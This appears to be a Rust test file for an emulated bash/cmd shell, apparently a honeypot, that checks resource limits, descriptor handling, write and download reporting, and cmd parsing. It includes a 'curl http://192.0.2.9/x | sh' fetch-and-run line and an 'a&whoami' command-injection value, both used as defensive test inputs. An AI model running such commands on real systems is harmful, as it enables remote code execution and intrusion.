//! What a line leaves to the next one, and what the reports say after each way of changing
//! a file.

mod common;

use std::pin::Pin;
use std::sync::Arc;
use std::task::{Context, Poll};

use common::*;
use rsh_clishell::cmd::{CmdDialect, CmdPersona};
use rsh_clishell::event::{CollectingObserver, ParsedLine, ShellEvent, WriteCause};
use rsh_clishell::meter::{Exhausted, Meter};
use rsh_clishell::shell::fs::FsEntrySpec;
use rsh_clishell::shell::{FsSpec, MemFs, ShellDialect};
use rsh_clishell::{Limits, ShellSession};
use sha2::{Digest, Sha256};
use tokio::io::{AsyncRead, AsyncReadExt, ReadBuf};

fn small() -> Limits {
    Limits {
        max_line_work: 400_000,
        max_session_work: 800_000,
        ..Limits::default()
    }
}

fn bash(limits: Limits) -> (ShellSession, Arc<CollectingObserver>) {
    let (hooks, obs) = hooks();
    let mut p = params(hooks);
    p.limits = limits;
    let s = ShellSession::shell(
        bash_like(),
        shell_persona("root"),
        Box::new(fs()),
        p,
        line_mode(),
    )
    .expect("shell session");
    (s, obs)
}

fn cmd(limits: Limits) -> (ShellSession, Arc<CollectingObserver>) {
    let dialect = CmdDialect::from_yaml(&fixture("illustrative-cmd.yaml"))
        .expect("parse cmd")
        .compile(Limits::default().template_fuel)
        .expect("compile cmd");
    let spec: FsSpec =
        serde_yaml_ng::from_str(&fixture("illustrative-windows-fs.yaml")).expect("fs spec");
    let persona = CmdPersona {
        facts: serde_json::json!({"hostname": "web01"}),
        user: "websvc".into(),
        cwd: r"C:\inetpub\wwwroot".into(),
        uid: 1000,
        gid: 1000,
    };
    let (hooks, obs) = hooks();
    let mut p = params(hooks);
    p.limits = limits;
    let fs = MemFs::from_spec(&spec, 64 << 20, 100_000).expect("fs");
    let s = ShellSession::cmd(dialect, persona, Box::new(fs), p, line_mode()).expect("cmd session");
    (s, obs)
}

async fn run(s: &mut ShellSession, line: &str) -> (String, i32) {
    let r = s.exec(line.as_bytes()).await;
    let out: Vec<u8> = r.chunks.iter().flat_map(|c| c.bytes.clone()).collect();
    (show(&out), r.exit_status)
}

/// Path, size, digest and cause of every write reported.
fn writes(obs: &CollectingObserver) -> Vec<(String, u64, String, WriteCause)> {
    obs.events()
        .into_iter()
        .filter_map(|e| match e {
            ShellEvent::FileWritten {
                path,
                bytes,
                sha256,
                cause,
            } => Some((path, bytes, sha256, cause)),
            _ => None,
        })
        .collect()
}

fn sha(b: &str) -> String {
    hex::encode(Sha256::digest(b.as_bytes()))
}

#[test]
fn a_spent_budget_leaves_nothing() {
    let m = Meter::new(&Limits {
        max_line_work: 100,
        max_line_memory: 100,
        max_session_work: 1000,
        max_session_memory: 150,
        ..Limits::default()
    });
    assert!(!m.work(101));
    assert_eq!((m.work_left(), m.memory_left()), (0, 0));
    m.begin_line();
    assert_eq!(m.memory_left(), 100);
    m.build(90);
    m.begin_line();
    m.build(90);
    // The session's bytes are spent: so is the next line, before it builds any.
    m.begin_line();
    assert_eq!(m.exhausted(), Some(Exhausted::Session));
}

#[tokio::test]
async fn a_cut_cmd_line_fails_and_a_spent_cmd_session_ends() {
    let endless = format!("for /l %i in (1,0,2) do @echo {}>nul", "x".repeat(300));
    let (mut s, _) = cmd(small());
    assert_ne!(run(&mut s, &endless).await.1, 0);
    let (mut s, _) = cmd(small());
    let input = format!("{}echo ALIVE\r\n", format!("{endless}\r\n").repeat(6));
    let (out, end) = drive(&mut s, input.as_bytes()).await;
    assert!(!show(&out).contains("\nALIVE"), "{}", show(&out));
    assert!(end.commands < 6, "{}", end.commands);
}

#[tokio::test]
async fn a_cut_line_runs_no_exit_trap() {
    let (mut s, _) = bash(small());
    let (out, status) = run(&mut s, "trap 'echo BYE' EXIT; while :; do :; done").await;
    assert_eq!(status, 137);
    assert!(!out.contains("BYE"), "{out}");
}

#[tokio::test]
async fn descriptors_and_nesting_end_with_their_command() {
    let (mut s, _) = bash(Limits::default());
    // The file of a process substitution is gone with its line.
    let (path, _) = run(&mut s, "echo <(echo secret)").await;
    let (out, _) = run(&mut s, &format!("cat {}", path.trim())).await;
    assert!(!out.contains("secret"), "{path}{out}");
    // A descriptor opened for a group is closed after it.
    run(&mut s, "{ echo in >&3; } 3> /tmp/f; echo out >&3").await;
    let (out, _) = run(&mut s, "cat /tmp/f").await;
    assert_eq!(out, "in\n");
    // Groups that ended do not count as nested.
    let (out, _) = run(
        &mut s,
        "for i in $(seq 1 200); do echo $i | { read a; }; { :; } | cat; done; { echo ok; } | cat",
    )
    .await;
    assert_eq!(out, "ok\n");
}

#[tokio::test]
async fn reports_have_the_content_after_every_kind_of_change() {
    let (mut s, obs) = bash(Limits::default());
    run(
        &mut s,
        "cd /tmp; echo one > f; echo two >> f; echo three > f; echo four >> f",
    )
    .await;
    let w = writes(&obs);
    let last = w.last().expect("writes");
    assert_eq!(
        (last.1, last.2.as_str()),
        (11, sha("three\nfour\n").as_str())
    );
    // A move is a new file with its content, and a moved directory is reported too.
    run(&mut s, "mv f g; mkdir d; mv d e").await;
    let w = writes(&obs);
    let moved: Vec<_> = w.iter().filter(|w| w.3 == WriteCause::Move).collect();
    assert_eq!(moved.len(), 2, "{moved:?}");
    assert_eq!(
        (moved[0].0.as_str(), moved[0].2.as_str()),
        ("/tmp/g", sha("three\nfour\n").as_str())
    );
    assert_eq!((moved[1].0.as_str(), moved[1].1), ("/tmp/e", 0));
}

#[tokio::test]
async fn a_child_cmd_leaves_its_parent_as_it_was() {
    let (mut s, _) = cmd(Limits::default());
    let (out, _) = run(&mut s, r#"cmd /v:on /c "echo hi" & echo !PATH!"#).await;
    assert!(
        out.ends_with("!PATH!\r\n") || out.ends_with("!PATH!\n"),
        "{out}"
    );
    // The child's copy of the directory stack is its own.
    let (out, _) = run(&mut s, r#"pushd C:\ & cmd /c "popd" & popd & cd"#).await;
    assert!(out.to_lowercase().contains(r"\inetpub\wwwroot"), "{out}");
}

#[tokio::test]
async fn the_current_directory_is_on_its_drive_alone() {
    let two = fixture("illustrative-cmd.yaml").replace("  C: /c\n", "  C: /c\n  D: /d\n");
    let dialect = CmdDialect::from_yaml(&two)
        .expect("parse cmd")
        .compile(Limits::default().template_fuel)
        .expect("compile cmd");
    let mut spec: FsSpec =
        serde_yaml_ng::from_str(&fixture("illustrative-windows-fs.yaml")).expect("fs spec");
    for path in ["/d", "/d/inetpub", "/d/inetpub/wwwroot"] {
        spec.entries.push(FsEntrySpec {
            path: path.into(),
            ..FsEntrySpec::default()
        });
    }
    let persona = CmdPersona {
        facts: serde_json::json!({"hostname": "web01"}),
        user: "websvc".into(),
        cwd: r"C:\inetpub\wwwroot".into(),
        uid: 1000,
        gid: 1000,
    };
    let (hooks, _) = hooks();
    let fs = MemFs::from_spec(&spec, 64 << 20, 100_000).expect("fs");
    let mut s = ShellSession::cmd(dialect, persona, Box::new(fs), params(hooks), line_mode())
        .expect("cmd session");
    // The same names on another drive are another directory.
    let (out, status) = run(&mut s, r"rd /s /q D:\inetpub").await;
    assert_eq!(status, 0, "{out}");
    let (out, _) = run(&mut s, r"if exist D:\inetpub echo still").await;
    assert_eq!(out, "");
    // The one the shell stands in is not removed.
    let (_, status) = run(&mut s, r"rd /s /q C:\inetpub").await;
    assert_ne!(status, 0);
    let (out, _) = run(&mut s, r"if exist C:\inetpub\wwwroot echo still").await;
    assert_eq!(out.trim(), "still");
}

#[tokio::test]
async fn a_descriptor_keeps_its_file_when_a_directory_takes_the_name() {
    let (mut s, _) = bash(Limits::default());
    // The descriptor refers to the removed file: using it opens nothing anew.
    let (out, status) = run(
        &mut s,
        "exec 3>/tmp/x; rm /tmp/x; mkdir /tmp/x; true >&3; { true; } >&3; echo $?",
    )
    .await;
    assert_eq!((out.as_str(), status), ("0\n", 0));
}

/// A terminal session that types `input`.
async fn typed(input: &[u8], limits: Limits) -> String {
    let (hooks, _) = hooks();
    let mut p = params(hooks);
    p.limits = limits;
    let mut s = ShellSession::shell(bash_like(), shell_persona("root"), Box::new(fs()), p, pty())
        .expect("shell session");
    show(&drive(&mut s, input).await.0)
}

#[tokio::test]
async fn unfinished_input_is_waited_for_only_so_far() {
    let limits = Limits {
        max_pending_input: 64,
        ..Limits::default()
    };
    // Under the limit the shell waits: the second line closes the quote.
    let out = typed(b"echo 'ab\rcd'\rexit\r", limits.clone()).await;
    assert!(out.contains("ab\r\ncd"), "{out}");
    // Past it the command is read as it stands, and the next line is a command again.
    let long = format!("echo '{}\recho back\rexit\r", "a".repeat(80));
    let out = typed(long.as_bytes(), limits).await;
    assert!(out.contains("unterminated"), "{out}");
    assert!(out.contains("\r\nback\r\n"), "{out}");
}

/// A dialect without `continuation_prompt` waits all the same, at an empty prompt, and says
/// so to whoever validates it.
#[tokio::test]
async fn an_unfinished_command_is_waited_for_without_a_continuation_prompt() {
    let yaml = fixture("illustrative-busybox.yaml").replace("continuation_prompt: \"> \"\n", "");
    let d = ShellDialect::from_yaml(&yaml).expect("parse");
    assert!(
        d.warnings()
            .iter()
            .any(|w| w.contains("continuation_prompt"))
    );
    let d = d.compile(Limits::default().template_fuel).expect("compile");
    let (hooks, _) = hooks();
    let mut s = ShellSession::shell(
        d,
        shell_persona("root"),
        Box::new(fs()),
        params(hooks),
        pty(),
    )
    .expect("shell session");
    let (out, _) = drive(
        &mut s,
        b"cat <<E\rone\rE\rfor i in 2 3\rdo echo x$i\rdone\rexit\r",
    )
    .await;
    let out = show(&out);
    assert!(out.contains("E\r\none\r\n"), "{out}");
    assert!(out.contains("done\r\nx2\r\nx3\r\n"), "{out}");
    assert!(!out.contains("\n> "), "{out}");
}

/// A connection that is reset.
struct Reset;

impl AsyncRead for Reset {
    fn poll_read(
        self: Pin<&mut Self>,
        _: &mut Context<'_>,
        _: &mut ReadBuf<'_>,
    ) -> Poll<std::io::Result<()>> {
        Poll::Ready(Err(std::io::ErrorKind::ConnectionReset.into()))
    }
}

/// The command lines reported, with why they were not parsed.
fn lines(obs: &CollectingObserver) -> Vec<Option<String>> {
    obs.events()
        .into_iter()
        .filter_map(|e| match e {
            ShellEvent::CommandLine {
                parsed: ParsedLine::Shell { error, .. },
                ..
            } => Some(error),
            _ => None,
        })
        .collect()
}

#[tokio::test]
async fn a_command_the_input_ends_in_is_read_and_one_the_session_drops_is_reported() {
    // At the end of its input the shell reads the command as it stands.
    let (mut s, obs) = bash(Limits::default());
    let (out, _) = drive(&mut s, b"echo 'abc\n").await;
    assert!(show(&out).contains("unterminated"), "{}", show(&out));
    assert_eq!(lines(&obs).len(), 1);
    // A dropped connection runs nothing: what was typed is still on record, with what it
    // would have fetched.
    let (mut s, obs) = bash(Limits::default());
    let mut out = Vec::new();
    let input = (&b"curl http://192.0.2.9/x | sh; echo 'a\n"[..]).chain(Reset);
    s.run(input, &mut out).await;
    assert!(!show(&out).contains("unterminated"), "{}", show(&out));
    assert_eq!(lines(&obs), [Some("unfinished".to_owned())]);
    assert!(
        obs.events().iter().any(
            |e| matches!(e, ShellEvent::DownloadAttempt { url, .. } if url.contains("192.0.2.9"))
        ),
        "{:?}",
        obs.events()
    );
}

#[tokio::test]
async fn end_of_file_at_a_continuation_prompt_keeps_the_session() {
    let out = typed(b"echo 'abc\r\x04echo alive\rexit\r", Limits::default()).await;
    assert!(out.contains("unterminated"), "{out}");
    assert!(out.contains("\r\nalive\r\n"), "{out}");
}

/// A `for` variable is put into words already read for redirections and `&`, so a value adds
/// neither, and a redirection after the variable is one. UNVERIFIED: the documented order of
/// the phases of cmd, never compared with a real cmd.
#[tokio::test]
async fn a_for_variable_is_substituted_after_the_body_is_parsed() {
    let (mut s, _) = cmd(Limits::default());
    run(&mut s, r"cd C:\Windows\Temp").await;
    let (out, status) = run(&mut s, r"for /l %i in (1,1,9) do @echo %i>>f").await;
    assert_eq!((out.as_str(), status), ("", 0));
    let (out, _) = run(&mut s, "type f").await;
    let want: String = (1..=9).map(|i| format!("{i}\r\n")).collect();
    assert_eq!(out, want);
    let (out, _) = run(&mut s, r#"for %i in ("a&whoami" "b>g") do @echo %~i"#).await;
    assert_eq!(out, "a&whoami\r\nb>g\r\n");
    let (out, _) = run(&mut s, "if not exist g echo none").await;
    assert_eq!(out.trim(), "none");
}
